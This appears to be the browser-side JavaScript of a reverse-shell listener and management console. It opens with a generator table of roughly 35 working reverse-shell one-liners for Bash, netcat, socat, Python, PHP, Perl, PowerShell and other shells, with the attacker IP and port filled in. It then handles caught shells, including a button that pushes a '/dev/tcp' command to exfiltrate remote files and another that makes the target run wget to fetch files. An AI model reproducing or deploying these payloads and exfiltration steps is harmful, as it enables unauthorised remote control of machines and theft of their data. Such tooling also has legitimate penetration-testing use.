let shellPollTimer = null;

// Shell tabs: sessionId -> { ws, term, fitAddon, tabEl, containerEl }
const shellTabs = new Map();
let activeShellId = null;

// === Reverse Shell Generator ===
const REVSHELLS = [
  {cat:"Bash",name:"Bash -i",cmd:`{shell} -i >& /dev/tcp/{ip}/{port} 0>&1`,os:["linux"]},
  {cat:"Bash",name:"Bash 196",cmd:`0<&196;exec 196<>/dev/tcp/{ip}/{port}; {shell} <&196 >&196 2>&196`,os:["linux"]},
  {cat:"Bash",name:"Bash 5",cmd:`{shell} -i 5<> /dev/tcp/{ip}/{port} 0<&5 1>&5 2>&5`,os:["linux"]},
  {cat:"Bash",name:"Bash UDP",cmd:`{shell} -i >& /dev/udp/{ip}/{port} 0>&1`,os:["linux"]},
  {cat:"Netcat",name:"nc mkfifo",cmd:`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|{shell} -i 2>&1|nc {ip} {port} >/tmp/f`,os:["linux"]},
  {cat:"Netcat",name:"nc -e",cmd:`nc {ip} {port} -e {shell}`,os:["linux"]},
  {cat:"Netcat",name:"nc -c",cmd:`nc -c {shell} {ip} {port}`,os:["linux"]},
  {cat:"Netcat",name:"nc.exe -e",cmd:`nc.exe {ip} {port} -e {shell}`,os:["windows"]},
  {cat:"Netcat",name:"ncat -e",cmd:`ncat {ip} {port} -e {shell}`,os:["linux"]},
  {cat:"Netcat",name:"ncat.exe",cmd:`ncat.exe {ip} {port} -e {shell}`,os:["windows"]},
  {cat:"Netcat",name:"BusyBox nc",cmd:`busybox nc {ip} {port} -e {shell}`,os:["linux"]},
  {cat:"Socat",name:"socat",cmd:`socat TCP:{ip}:{port} EXEC:{shell}`,os:["linux"]},
  {cat:"Socat",name:"socat TTY",cmd:`socat TCP:{ip}:{port} EXEC:'{shell}',pty,stderr,setsid,sigint,sane`,os:["linux"]},
  {cat:"Python",name:"Python3 short",cmd:`python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{ip}",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("{shell}")'`,os:["linux"]},
  {cat:"Python",name:"Python3",cmd:`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("{shell}")'`,os:["linux"]},
  {cat:"Python",name:"Python2",cmd:`python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("{shell}")'`,os:["linux"]},
  {cat:"Python",name:"Python3 Win",cmd:`python3 -c "import socket,subprocess,threading;s=socket.socket();s.connect(('{ip}',{port}));[threading.Thread(target=lambda f=f:exec('import os;[os.dup2(s.fileno(),fd)for fd in(0,1,2)]')or subprocess.call(['{shell}'])).start()for _ in[0]]"`,os:["windows"]},
  {cat:"PHP",name:"PHP exec",cmd:`php -r '$sock=fsockopen("{ip}",{port});exec("{shell} <&3 >&3 2>&3");'`,os:["linux"]},
  {cat:"PHP",name:"PHP system",cmd:`php -r '$sock=fsockopen("{ip}",{port});system("{shell} <&3 >&3 2>&3");'`,os:["linux"]},
  {cat:"PHP",name:"PHP passthru",cmd:`php -r '$sock=fsockopen("{ip}",{port});passthru("{shell} <&3 >&3 2>&3");'`,os:["linux"]},
  {cat:"PHP",name:"PHP popen",cmd:`php -r '$sock=fsockopen("{ip}",{port});popen("{shell} -i <&3 >&3 2>&3","r");'`,os:["linux"]},
  {cat:"Perl",name:"Perl",cmd:`perl -e 'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("{shell} -i");};'`,os:["linux"]},
  {cat:"Perl",name:"Perl no sh",cmd:`perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"{ip}:{port}");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'`,os:["linux"]},
  {cat:"Ruby",name:"Ruby",cmd:`ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("{ip}",{port}))'`,os:["linux"]},
  {cat:"Node.js",name:"Node.js",cmd:`require('child_process').exec('nc -e {shell} {ip} {port}')`,os:["linux"]},
  {cat:"Lua",name:"Lua",cmd:`lua -e "require('socket');require('os');t=socket.tcp();t:connect('{ip}','{port}');os.execute('{shell} -i <&3 >&3 2>&3');"`,os:["linux"]},
  {cat:"PowerShell",name:"PS #1",cmd:`powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s = $client.GetStream();[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb = (iex $data 2>&1 | Out-String);$sb2 = $sb + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sendbyte,0,$sendbyte.Length);$s.Flush()};$client.Close()"`,os:["windows"]},
  {cat:"PowerShell",name:"PS #2 hidden",cmd:`powershell -nop -W hidden -noni -ep bypass -c "$TCPClient = New-Object Net.Sockets.TCPClient('{ip}',{port});$NetworkStream = $TCPClient.GetStream();$StreamWriter = New-Object IO.StreamWriter($NetworkStream);function WriteToStream ($String) {[byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()}WriteToStream '';while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()"`,os:["windows"]},
  {cat:"Other",name:"Awk",cmd:`awk 'BEGIN {s = "/inet/tcp/0/{ip}/{port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`,os:["linux"]},
  {cat:"Other",name:"OpenSSL",cmd:`mkfifo /tmp/s; {shell} -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {ip}:{port} > /tmp/s; rm /tmp/s`,os:["linux"]},
  {cat:"Other",name:"Zsh",cmd:`zsh -c 'zmodload zsh/net/tcp && ztcp {ip} {port} && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'`,os:["linux"]},
  {cat:"Other",name:"Telnet",cmd:`TF=$(mktemp -u);mkfifo $TF && telnet {ip} {port} 0<$TF | {shell} 1>$TF`,os:["linux"]},
  {cat:"Other",name:"Curl",cmd:`C='curl -Ns telnet://{ip}:{port}'; $C </dev/null 2>&1 | {shell} 2>&1 | $C >/dev/null`,os:["linux"]},
];

const shellMainView = document.getElementById("shell-main-view");
const shellGenToggle = document.getElementById("shell-gen-toggle");
const shellGen = document.getElementById("shell-gen");
const shellGenList = document.getElementById("shell-gen-list");
const rshIp = document.getElementById("rsh-ip");
const rshPort = document.getElementById("rsh-port");
const rshShell = document.getElementById("rsh-shell");
let shellGenOsFilter = "all";

// Init generator defaults
rshIp.value = getHostname();
rshIp.placeholder = getHostname();
rshPort.value = window.TWEAKER.shellPort;

shellGenToggle.onclick = () => {
  const open = shellGen.classList.toggle("hidden");
  shellGenToggle.innerHTML = (open ? "&#9654;" : "&#9660;") + " Shell Generator";
  if (!open) renderShellGen();
};

rshIp.addEventListener("input", renderShellGen);
rshPort.addEventListener("input", renderShellGen);
rshShell.addEventListener("change", renderShellGen);

document.querySelectorAll(".filter-btn").forEach((btn) => {
  btn.addEventListener("click", () => {
    document.querySelectorAll(".filter-btn").forEach((b) => b.classList.remove("active"));
    btn.classList.add("active");
    shellGenOsFilter = btn.dataset.os;
    renderShellGen();
  });
});

function renderShellGen() {
  const ip = rshIp.value || getHostname();
  const port = rshPort.value || window.TWEAKER.shellPort;
  const shell = rshShell.value;
  const os = shellGenOsFilter;

  const groups = {};
  REVSHELLS.forEach((t) => {
    if (os !== "all" && !t.os.includes(os)) return;
    if (!groups[t.cat]) groups[t.cat] = [];
    const cmd = t.cmd
      .replace(/\{ip\}/g, ip)
      .replace(/\{port\}/g, port)
      .replace(/\{shell\}/g, shell);
    groups[t.cat].push({ name: t.name, cmd });
  });

  shellGenList.innerHTML = "";
  Object.keys(groups).forEach((cat) => {
    const hdr = document.createElement("div");
    hdr.className = "shell-gen-cat-header";
    hdr.textContent = "\u25BE " + cat + " (" + groups[cat].length + ")";
    const list = document.createElement("div");

    hdr.onclick = () => {
      const collapsed = list.classList.toggle("hidden");
      hdr.textContent = (collapsed ? "\u25B8 " : "\u25BE ") + cat + " (" + groups[cat].length + ")";
    };

    groups[cat].forEach((item) => {
      const div = document.createElement("div");
      div.className = "shell-gen-cmd";
      div.innerHTML =
        '<span class="shell-gen-name">' + esc(item.name) + "</span><code>" + esc(item.cmd) + "</code>";
      div.title = item.cmd;
      div.onclick = () => copyText(item.cmd);
      list.appendChild(div);
    });

    shellGenList.appendChild(hdr);
    shellGenList.appendChild(list);
  });
}

// === Active Shells ===
async function loadShells() {
  try {
    const res = await fetch("/api/shells");
    const data = await res.json();
    renderShells(data.shells || []);
  } catch (e) {
    shellList.innerHTML = "<li>Error loading shells</li>";
  }
}

function renderShells(shells) {
  shellList.innerHTML = "";
  if (shells.length === 0) {
    shellList.innerHTML = "<li>No active shells</li>";
    return;
  }
  shells.forEach((s) => {
    const li = document.createElement("li");
    li.innerHTML =
      "<span>#" + s.id + " &mdash; " + esc(s.remote_addr) + "</span>" +
      '<span class="shell-actions">' +
      '<button onclick="connectShell(' + s.id + ",'" + esc(s.remote_addr) + "'" + ')">Connect</button>' +
      '<button onclick="killShell(' + s.id + ')">Kill</button>' +
      "</span>";
    shellList.appendChild(li);
  });
}

function startShellPolling() {
  stopShellPolling();
  shellPollTimer = setInterval(loadShells, 3000);
}

function stopShellPolling() {
  if (shellPollTimer) {
    clearInterval(shellPollTimer);
    shellPollTimer = null;
  }
}

window.killShell = async function (id) {
  await fetch("/api/shells/" + id, { method: "DELETE" });
  loadShells();
};

// === Terminal (xterm.js + multi-tab) ===
const decoder = new TextDecoder("utf-8", { fatal: false });

function createShellTab(id, addr) {
  // Create terminal container div
  const containerEl = document.createElement("div");
  containerEl.className = "xterm-wrapper";
  termContainer.appendChild(containerEl);

  // Create xterm instance
  const term = new Terminal({
    cursorBlink: true,
    convertEol: true,
    fontSize: 14,
    fontFamily: "'JetBrains Mono', 'Consolas', 'SF Mono', monospace",
    theme: {
      background: "#1e1e1e",
      foreground: "#cccccc",
      cursor: "#cccccc",
      selectionBackground: "rgba(255,255,255,0.2)",
    },
    allowProposedApi: true,
  });

  const fitAddon = new FitAddon.FitAddon();
  term.loadAddon(fitAddon);
  term.open(containerEl);

  // Delay fit to ensure container is laid out
  requestAnimationFrame(() => {
    try { fitAddon.fit(); } catch (_) {}
  });

  // WebSocket
  const proto = location.protocol === "https:" ? "wss:" : "ws:";
  const ws = new WebSocket(proto + "//" + location.host + "/ws/shell/" + id);
  ws.binaryType = "arraybuffer";

  ws.onmessage = (e) => {
    term.write(new Uint8Array(e.data));
  };

  ws.onclose = () => {
    term.write("\r\n\x1b[90m[Connection closed]\x1b[0m\r\n");
  };

  // Per-character input
  term.onData((data) => {
    if (ws.readyState === WebSocket.OPEN) {
      ws.send(new TextEncoder().encode(data));
    }
  });

  // Binary input (for paste)
  term.onBinary((data) => {
    if (ws.readyState === WebSocket.OPEN) {
      const buf = new Uint8Array(data.length);
      for (let i = 0; i < data.length; i++) buf[i] = data.charCodeAt(i);
      ws.send(buf);
    }
  });

  // Tab element
  const tabEl = document.createElement("div");
  tabEl.className = "shell-tab";
  tabEl.innerHTML = '<span class="shell-tab-label">#' + id + '</span><span class="shell-tab-close">&times;</span>';
  tabEl.querySelector(".shell-tab-label").onclick = () => switchShellTab(id);
  tabEl.querySelector(".shell-tab-close").onclick = (e) => {
    e.stopPropagation();
    closeShellTab(id);
  };
  shellTabBar.appendChild(tabEl);

  const entry = { ws, term, fitAddon, tabEl, containerEl, addr };
  shellTabs.set(id, entry);

  return entry;
}

function switchShellTab(id) {
  activeShellId = id;

  shellTabs.forEach((tab, tabId) => {
    const isActive = tabId === id;
    tab.containerEl.style.display = isActive ? "" : "none";
    tab.tabEl.classList.toggle("active", isActive);
    if (isActive) {
      requestAnimationFrame(() => {
        try { tab.fitAddon.fit(); } catch (_) {}
        tab.term.focus();
      });
    }
  });
}

function closeShellTab(id) {
  const tab = shellTabs.get(id);
  if (!tab) return;

  tab.ws.close();
  tab.term.dispose();
  tab.tabEl.remove();
  tab.containerEl.remove();
  shellTabs.delete(id);

  if (activeShellId === id) {
    // Switch to another tab or go back
    const remaining = Array.from(shellTabs.keys());
    if (remaining.length > 0) {
      switchShellTab(remaining[remaining.length - 1]);
    } else {
      goBackFromTerminal();
    }
  }
}

function goBackFromTerminal() {
  // Close all tabs
  shellTabs.forEach((tab) => {
    tab.ws.close();
    tab.term.dispose();
    tab.tabEl.remove();
    tab.containerEl.remove();
  });
  shellTabs.clear();
  activeShellId = null;

  shellTerminal.classList.add("hidden");
  shellMainView.classList.remove("hidden");
  document.querySelector(".container").classList.remove("fullscreen");
  loadShells();
  startShellPolling();
}

window.connectShell = function (id, addr) {
  stopShellPolling();
  shellMainView.classList.add("hidden");
  shellTerminal.classList.remove("hidden");

  // If tab already exists, just switch to it
  if (shellTabs.has(id)) {
    switchShellTab(id);
    return;
  }

  createShellTab(id, addr);
  switchShellTab(id);
};

termBack.onclick = goBackFromTerminal;

// ResizeObserver for auto-fitting
const termResizeObserver = new ResizeObserver(() => {
  if (activeShellId !== null) {
    const tab = shellTabs.get(activeShellId);
    if (tab) {
      try { tab.fitAddon.fit(); } catch (_) {}
    }
  }
});
termResizeObserver.observe(termContainer);

// === Fullscreen toggle ===
document.getElementById("term-fullscreen-btn").onclick = () => {
  document.querySelector(".container").classList.toggle("fullscreen");
  // Re-fit after transition
  setTimeout(() => {
    if (activeShellId !== null) {
      const tab = shellTabs.get(activeShellId);
      if (tab) {
        try { tab.fitAddon.fit(); } catch (_) {}
      }
    }
  }, 200);
};

// === Download button ===
document.getElementById("term-download-btn").onclick = () => {
  if (activeShellId === null) return;
  const tab = shellTabs.get(activeShellId);
  if (!tab || tab.ws.readyState !== WebSocket.OPEN) return;

  const filePath = prompt("File path on server to download:");
  if (!filePath) return;
  const filename = filePath.split("/").pop() || "file";
  const host = getHost();
  const cmd = "wget http://" + host + "/dl/" + encodeURIComponent(filename) + " -O " + filename + "\n";
  tab.ws.send(new TextEncoder().encode(cmd));
};

// === Upload button ===
document.getElementById("term-upload-btn").onclick = async () => {
  if (activeShellId === null) return;
  const tab = shellTabs.get(activeShellId);
  if (!tab || tab.ws.readyState !== WebSocket.OPEN) return;

  const remotePath = prompt("Remote file path to exfiltrate:");
  if (!remotePath) return;
  const filename = remotePath.split("/").pop() || "caught_file";

  const res = await fetch("/api/files/catch", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ filename: filename }),
  });
  const data = await res.json();
  const port = data.port;
  const hostname = getHostname();
  const cmd = "cat " + remotePath + " > /dev/tcp/" + hostname + "/" + port + "\n";
  tab.ws.send(new TextEncoder().encode(cmd));
};

// === Command Templates ===
async function loadTemplates() {
  try {
    const res = await fetch("/api/templates");
    const data = await res.json();
    renderTemplateOptions(data.templates || []);
  } catch (_) {}
}

function renderTemplateOptions(templates) {
  templateSelect.innerHTML = '<option value="">Templates...</option>';
  templates.forEach((t) => {
    const opt = document.createElement("option");
    opt.value = t.cmd;
    opt.textContent = t.name;
    templateSelect.appendChild(opt);
  });
}

templateSelect.onchange = () => {
  const cmd = templateSelect.value;
  if (!cmd || activeShellId === null) { templateSelect.value = ""; return; }
  const tab = shellTabs.get(activeShellId);
  if (tab && tab.ws.readyState === WebSocket.OPEN) {
    tab.ws.send(new TextEncoder().encode(cmd));
  }
  templateSelect.value = "";
};

loadTemplates();
